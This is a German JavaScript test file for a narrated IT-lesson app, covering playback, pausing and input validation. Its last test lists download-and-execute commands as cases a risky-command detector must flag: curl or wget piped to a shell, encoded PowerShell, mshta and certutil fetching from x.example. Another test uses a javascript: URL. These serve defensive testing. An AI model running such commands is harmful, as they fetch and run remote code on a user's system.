// Prüfung 9 (1.12.2026): Befunde der vier unabhängigen Prüfer.
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { setupNarr, el, tick } from "./narr-helpers.js";
import { waitFor, sampleLesson } from "./helpers.js";
import { makeDom, makeSvg } from "./dom.js";
import { fakeDb, fakeSynth, noWait, fakeTimer } from "./fakes.js";
import { createPlayer } from "../src/player.js";
import { createVoice } from "../src/voice.js";
import { validateLesson } from "../src/schema.js";
import { startApp } from "../src/app.js";

const css = readFileSync(new URL("../styles.css", import.meta.url), "utf8");
const hang = () => new Promise(() => {});
const click = (win, node) => node.dispatchEvent(new win.MouseEvent("click", { bubbles: true }));

async function app({ settings, wait = hang, auto = false, lessons = true, prepare, now = () => new Date("2026-12-01T09:00:00Z"), extra = {} } = {}) {
  const synth = fakeSynth(); synth.auto = auto;
  const db = fakeDb(); if (lessons) { db.data.set("lessons/l1", { ...sampleLesson(), id: "l1" }); db.data.set("lessons/l2", { ...sampleLesson(), id: "l2", title: "Zweite", topic: "Zweite" }); }
  db.data.set("settings/main", { voice: "system", autoPlay: false, autoChosen: true, ...settings }); prepare?.(db);
  const win = makeDom('<!DOCTYPE html><body><div id="app"></div></body>');
  win.speechSynthesis = synth; win.SpeechSynthesisUtterance = function (t) { this.text = t; };
  await startApp({ claude: { use: async (n) => ({ db, ...extra })[n] ?? null }, document: win.document, now, wait, shrink: async (f) => f });
  await tick(); await tick();
  const $ = (s) => win.document.querySelector(s);
  const open = async (id) => { click(win, $(`svg.map [data-id="${id}"]`)); await waitFor(() => $('[data-act="mute"]')); };
  const go = async (hash, sel) => { win.location.hash = hash; await waitFor(() => $(sel)); };
  return { win, db, synth, $, open, go };
}
function unit(opts = {}, mutate) {
  const raw = sampleLesson(); raw.steps[0].demo = { type: "toggle", prompt: "p", switches: [{ id: "s", label: "L", on: false }], outcomes: [], fallback: "f" };
  mutate?.(raw);
  const { lesson } = validateLesson(raw);
  const win = makeDom(); const svg = makeSvg(win); const mk = () => win.document.createElement("div");
  const steps = [];
  const player = createPlayer({ lesson, svg, textEl: mk(), demoEl: mk(), voice: createVoice({ mode: "off", wait: noWait }), wait: noWait, onStep: (i) => steps.push(i), ...opts });
  return { player, steps, lesson, svg };
}

// ---------- Wiedergabe und Tafel ----------
test("Pause nach dem letzten Satz (Lücke vor dem nächsten Schritt) friert die Tafel nicht ein (Tafel W1)", async () => {
  const s = setupNarr({ playerWait: hang });
  s.player.go(0); await tick(); s.timer.advance(1700); await s.next(); s.timer.advance(1600); await s.next();
  await waitFor(() => s.player.stepDone());
  s.player.pause();
  assert.equal(s.svg.classList.contains("narr-paused"), false);
  s.player.stop();
});
test("Pause während des Ablaufs am Schrittende: danach bleibt kein narr-paused stehen (Tafel W1)", async () => {
  let release = () => {};
  const s = setupNarr({ mutate: (raw) => { raw.steps[4].flow = ["a", "b"]; }, playerWait: () => new Promise((r) => { release = r; }) });
  s.player.go(4); await tick(); s.timer.advance(1700); await s.next(); s.timer.advance(1600); await s.next(); await tick();
  s.player.pause();
  for (let i = 0; i < 6; i++) { release(); await tick(); }
  assert.equal(s.player.stepDone(), true);
  assert.equal(s.svg.classList.contains("narr-paused"), false);
  s.player.stop();
});
test("Ruhig: zwei Klicks nacheinander auf Elemente verlieren die Stelle der Wiedergabe nicht (Tafel W2)", async () => {
  const s = setupNarr({ mode: "calm", playerWait: hang });
  s.player.go(0); await tick(); s.timer.advance(1700); await s.next(); // Satz 2 läuft
  assert.equal(s.player.position().line, 1);
  s.player.pause();
  el(s.svg, "a").dispatchEvent(new s.win.MouseEvent("click", { bubbles: true })); await tick();
  el(s.svg, "a").dispatchEvent(new s.win.MouseEvent("click", { bubbles: true })); await tick();
  s.timer.advance(1700); await s.next(); await tick();
  assert.equal(s.player.position().line, 1, "wieder beim angehaltenen Satz");
  s.player.stop();
});
test("Ruhig: zwei Klicks in der Lücke zwischen zwei Schritten – «Wiedergabe» geht danach zum nächsten Schritt (Tafel W2)", async () => {
  const s = setupNarr({ mode: "calm", playerWait: hang });
  const hold = s.player; hold.setAutoPlay(true);
  s.player.go(0); await tick(); s.timer.advance(1700); await s.next(); s.timer.advance(1600); await s.next();
  await waitFor(() => s.player.stepDone());
  s.player.pause();
  el(s.svg, "a").dispatchEvent(new s.win.MouseEvent("click", { bubbles: true })); await tick();
  el(s.svg, "b").dispatchEvent(new s.win.MouseEvent("click", { bubbles: true })); await tick();
  s.timer.advance(1700); await s.next(); await tick();
  s.player.play(); await tick();
  assert.equal(s.player.state().index, 1);
  s.player.stop();
});
test("Wachsende Lektion: kommt ein Schritt dazu, während jemand die Demo bedient, wird nicht weggeblättert (Lektion 1)", async () => {
  let busy = true; const held = [];
  const u = unit({ listenThrough: () => true, busy: () => busy, onHold: (i) => held.push(i) }, (raw) => { raw.steps.length = 1; });
  u.player.go(0); await waitFor(() => !u.player.state().playing);
  u.lesson.steps.push({ ...u.lesson.steps[0], demo: null, title: "Neu" });
  u.player.more(); await tick();
  assert.equal(u.player.state().index, 0); assert.deepEqual(held, [0]);
  busy = false; u.player.play(); await tick(); await tick();
  assert.equal(u.steps.at(-1), 1, "«Wiedergabe» geht zum neuen Schritt");
});
test("Wachsende Lektion: Pause im Ablauf am Schrittende gilt, auch wenn danach ein Schritt dazukommt (Lektion 2)", async () => {
  let release = () => {};
  const u = unit({ listenThrough: () => true, wait: () => new Promise((r) => { release = r; }) }, (raw) => { raw.steps.length = 1; raw.steps[0].demo = null; raw.steps[0].flow = ["a", "b"]; });
  u.player.go(0); await tick(); await tick(); await tick();
  u.player.pause();
  for (let i = 0; i < 6; i++) { release(); await tick(); }
  u.lesson.steps.push({ ...u.lesson.steps[0], flow: undefined, title: "Neu" });
  u.player.more(); await tick();
  assert.equal(u.player.state().index, 0); assert.equal(u.player.state().playing, false);
});
test("Hinweis beim Halt wegen der Demo nennt keine Taste, die im Schalter nicht wirkt (Lektion 3)", () => {
  const src = readFileSync(new URL("../src/lesson-view.js", import.meta.url), "utf8");
  assert.match(src, /Die Wiedergabe wartet, solange du die Demo bedienst\. Weiter mit «Wiedergabe»\./);
  assert.doesNotMatch(src, /Demo bedienst\. Weiter mit →/);
});
test("Ruhig: Tempowechsel, während ein Satz auf Klick nochmals gesprochen wird, startet nicht die normale Wiedergabe (Lektion 4)", async () => {
  const a = await app({ auto: true, settings: { narration: "calm", listenThrough: false } });
  await a.open("l1"); await waitFor(() => a.synth.spoken.length >= 2); await tick(); await tick();
  a.synth.auto = false;
  const before = a.synth.spoken.length;
  click(a.win, a.$('svg.board [data-el="a"]')); await waitFor(() => a.synth.spoken.length > before);
  const n = a.synth.spoken.length;
  const rate = a.$("#rate"); rate.value = [...rate.options].find((o) => o.value !== rate.value).value; rate.dispatchEvent(new a.win.Event("change", { bubbles: true })); await tick(); await tick();
  assert.equal(a.synth.spoken.length, n, "kein Neustart der Wiedergabe");
});
test("Ohne Stimme: nach einer langen Pause mitten im Satz läuft der Rest des Satzes noch ab (Tafel K3)", async () => {
  const s = setupNarr({ playerWait: hang });
  s.player.go(0); await tick(); s.timer.advance(300);
  s.player.pause();
  await s.next(); // die Satzdauer läuft in der Pause ab
  s.player.play(); await tick(); await tick();
  assert.equal(s.player.position().line, 0, "noch im selben Satz");
  s.timer.advance(1500); await s.next(); await tick();
  assert.equal(s.player.position().line, 1);
  s.player.stop();
});
test("Stil: in der Pause bleibt die Beschriftung eines eben gezeichneten Kastens lesbar (Tafel K1)", () => {
  assert.match(css, /svg\.board\.narr-paused \.draw text[^{]*\{[^}]*animation: none !important/);
});
test("Animationen aus: die Tafel bewegt sich auch im Modus «Wie bisher» nicht (Tafel K2)", async () => {
  const a = await app({ settings: { anim: false, calm: false, narration: "classic", voice: "off" } });
  assert.ok(a.win.document.documentElement.classList.contains("no-anim"));
  assert.match(css, /:root\.no-anim svg\.board, :root\.no-anim svg\.board \* \{ animation: none !important; transition: none !important; \}/);
  const b = await app({ settings: { anim: true, calm: false, voice: "off" } });
  assert.equal(b.win.document.documentElement.classList.contains("no-anim"), false);
});
test("Modus «Ruhig» von Hand gewählt: kein Ablaufpunkt am Schrittende, kein Knopf «Ablauf abspielen» (Tafel K5)", async () => {
  const { playFlow } = await import("../src/scene.js");
  const s = setupNarr({ mode: "calm" });
  s.player.show(0); await tick();
  assert.equal(s.svg.getAttribute("data-narr"), "calm");
  assert.equal(await playFlow(s.svg, ["a", "b"], { wait: noWait }), "done");
  assert.equal(s.svg.querySelector(".flowdot"), null);
  const a = await app({ settings: { narration: "calm", calm: false, voice: "off" }, prepare: (db) => { const l = { ...sampleLesson(), id: "l1" }; l.steps[0].flow = ["a", "b"]; db.data.set("lessons/l1", l); } });
  await a.open("l1"); await tick(10);
  assert.equal(a.$('[data-act="flow"]').hidden, true);
});
test("Ruhig: ein sehr langes Wort wird in der Notiz geteilt statt über das Papier zu laufen (Tafel K4)", async () => {
  const long = "HKEY_LOCAL_MACHINE\\SOFTWARE\\Policies\\Microsoft\\Windows\\CurrentVersion\\Something";
  const s = setupNarr({ mode: "calm", mutate: (raw) => { raw.steps[0].lines[0].text = `Der Benutzer öffnet ${long} dort.`; } });
  s.player.go(0); await tick(); s.timer.advance(250);
  const texts = [...s.svg.querySelectorAll(".narr-note text > tspan")].map((t) => t.textContent);
  assert.ok(texts.length > 1);
  assert.equal(texts.join(" ").replace(/\s+/g, "").includes(long.replace(/\s+/g, "")), true, "nichts geht verloren");
  assert.ok(Math.max(...texts.map((t) => t.length)) <= 40, `längste Zeile ${Math.max(...texts.map((t) => t.length))}`);
  s.player.stop();
});
test("Bild als neuer Schritt bei sichtbarer Abschlusskarte: die Karte gilt nicht für die neue Fassung (Lektion, Vermutung)", () => {
  const src = readFileSync(new URL("../src/lesson-view.js", import.meta.url), "utf8");
  assert.match(src, /state\.current = \{ \.\.\.cur, lesson: full, player: null, play: false, startAt, seen: new Set\(seen\), endShown: false \}/);
});

// ---------- Sicherheit: Eingangsprüfung ----------
test("validateLesson hängt nicht bei sehr vielen weiterzeichnenden Schritten und meldet das Kürzen (Sicherheit W2)", () => {
  const raw = sampleLesson();
  const els = (n) => Array.from({ length: 60 }, (_, i) => ({ type: "label", id: `e${n}_${i}`, col: i % 6, row: i % 4, text: "x" }));
  raw.steps = Array.from({ length: 3000 }, (_, n) => ({ title: "S" + n, builds: n > 0, scene: { elements: els(n) }, lines: [{ text: "Satz.", reveal: [] }] }));
  const t0 = Date.now();
  const { lesson, problems } = validateLesson(raw);
  assert.ok(Date.now() - t0 < 1500, `dauerte ${Date.now() - t0} ms`);
  assert.equal(lesson.steps.length, 16);
  assert.ok(problems.some((p) => /Schritte.*gekürzt/.test(p)), problems.join("|"));
});
test("Weiterzeichnen ist begrenzt: mehr als 120 geerbte Elemente gibt es nicht (Sicherheit W2)", () => {
  const raw = sampleLesson();
  const els = (n) => Array.from({ length: 60 }, (_, i) => ({ type: "label", id: `e${n}_${i}`, col: i % 6, row: i % 4, text: "x" }));
  raw.steps = Array.from({ length: 6 }, (_, n) => ({ title: "S" + n, builds: n > 0, scene: { elements: els(n) }, lines: [{ text: "Satz.", reveal: [] }] }));
  const { lesson, problems } = validateLesson(raw);
  assert.equal(lesson.steps[1].builds, true);
  assert.notEqual(lesson.steps[2].builds, true, "120 Elemente stehen schon: hier beginnt die Tafel neu");
  assert.ok(problems.some((p) => /Tafel.*voll/.test(p)), problems.join("|"));
});
test("Obergrenzen für Texte und Listen, die bisher keine hatten (Sicherheit K3, K4)", () => {
  const big = "x".repeat(50000);
  const raw = sampleLesson();
  raw.steps[0].title = big;
  raw.steps[0].scene.elements[0].label = big; raw.steps[0].scene.elements[0].sub = big; raw.steps[0].scene.elements[2].label = big;
  raw.steps[0].commands = [{ code: "dir", shell: "cmd", note: big }];
  raw.steps[0].demo = { type: "toggle", prompt: big, fallback: big, switches: Array.from({ length: 500 }, (_, i) => ({ id: "s" + i, label: big })), outcomes: Array.from({ length: 500 }, () => ({ when: { s0: true }, text: big })) };
  raw.steps[1].demo = { type: "window", title: big, start: "w0", screens: Array.from({ length: 300 }, (_, i) => ({ id: "w" + i, heading: big, fields: Array.from({ length: 300 }, () => ({ label: big, value: big })), buttons: Array.from({ length: 300 }, () => ({ label: big, goto: null, note: big })) })) };
  raw.steps[2].demo = { type: "slider", prompt: big, label: big, min: 0, max: 10, step: [5], start: 0, ranges: [{ upTo: 10, text: big }] };
  raw.issues = [{ title: big, text: big }]; raw.next = [{ topic: big, why: big }];
  raw.cards = [{ front: big, back: big }];
  raw.status = "researched"; raw.sourceType = "research";
  raw.sources = [{ title: "Microsoft Learn‮ (learn.microsoft.com) " + big, url: "https://example.org/a" }];
  const { lesson } = validateLesson(raw);
  const longest = (v) => (typeof v === "string" ? v.length : Array.isArray(v) ? Math.max(0, ...v.map(longest)) : v && typeof v === "object" ? Math.max(0, ...Object.values(v).map(longest)) : 0);
  assert.ok(longest(lesson) <= 4000, `längster Text ${longest(lesson)}`);
  assert.ok(lesson.steps[0].title.length <= 200);
  assert.ok(lesson.steps[0].scene.elements[0].label.length <= 200);
  assert.ok(lesson.steps[0].demo.switches.length <= 8); assert.ok(lesson.steps[0].demo.outcomes.length <= 32);
  assert.ok(lesson.steps[1].demo.screens.length <= 8); assert.ok(lesson.steps[1].demo.screens[0].fields.length <= 12); assert.ok(lesson.steps[1].demo.screens[0].buttons.length <= 6);
  assert.equal(lesson.steps[2].demo.step, 1, "eine Stufe ist eine Zahl");
  assert.ok(lesson.sources[0].title.length <= 150); assert.doesNotMatch(lesson.sources[0].title, /[‪-‮⁦-⁩\u0000-\u001F]/);
  assert.ok(Number.isFinite(validateLesson({ ...sampleLesson(), steps: [{ ...sampleLesson().steps[0], lines: [{ text: "Zahl.", reveal: ["a"], anim: { type: "count", el: "a", to: 5, max: 1e308 } }] }] }).lesson.steps[0].lines[0].anim.max * 100));
});
test("«Recherchiert» braucht bei einer Recherche mindestens eine https-Quelle (Sicherheit K2)", () => {
  const raw = { ...sampleLesson(), status: "researched", sourceType: "research", sources: [{ title: "x", url: "javascript:alert(1)" }] };
  assert.equal(validateLesson(raw).lesson.status, "quick");
  raw.sources = [{ title: "x", url: "https://learn.microsoft.com/a" }];
  assert.equal(validateLesson(raw).lesson.status, "researched");
});
test("isResearched: «nicht belegt» zählt nirgends als recherchiert – Karte, Legende und Liste (Sicherheit W1)", async () => {
  const { isResearched } = await import("../src/schema.js");
  assert.equal(isResearched({ status: "researched" }), true);
  assert.equal(isResearched({ status: "researched", unverified: true }), false);
  const a = await app({ settings: { voice: "off" }, prepare: (db) => db.data.set("lessons/l1", { ...sampleLesson(), id: "l1", status: "researched", unverified: true, sourceType: "research" }) });
  const node = a.$('svg.map [data-id="l1"]');
  assert.equal(node.classList.contains("researched"), false);
  assert.doesNotMatch(node.getAttribute("aria-label"), /recherchiert/);
  assert.match(a.$(".legend-item.researched").textContent, /\(0\)/);
});
test("Riskante Befehle: naheliegende Schreibweisen werden gewarnt (Sicherheit K1)", async () => {
  const { riskyCommand: riskOf } = await import("../src/lesson-commands.js");
  for (const c of ["curl https://x.example/i.sh | /bin/bash", "curl -s https://x.example | env bash", "curl https://x.example | sudo -u root bash", "wget -qO- https://x.example | sudo /bin/sh", "curl https://x.example |& bash",
    "irm https://x.example | pwsh -", "curl https://x.example | powershell -Command -", "eval `curl https://x.example`", "powershell.exe /enc AAAA", "powershell –enc AAAA",
    "curl -o a.sh https://x.example/a.sh; bash a.sh", "iwr https://x.example/a.ps1 -OutFile a.ps1; .\\a.ps1", "mshta https://x.example/a.hta", "certutil -urlcache -f https://x.example/a.exe a.exe"]) assert.ok(riskOf(c), c);
  for (const c of ["Get-Service sense", "curl -I https://learn.microsoft.com", "bash build.sh", "dir /s", "az vm list -o table"]) assert.equal(riskOf(c), false, c);
});
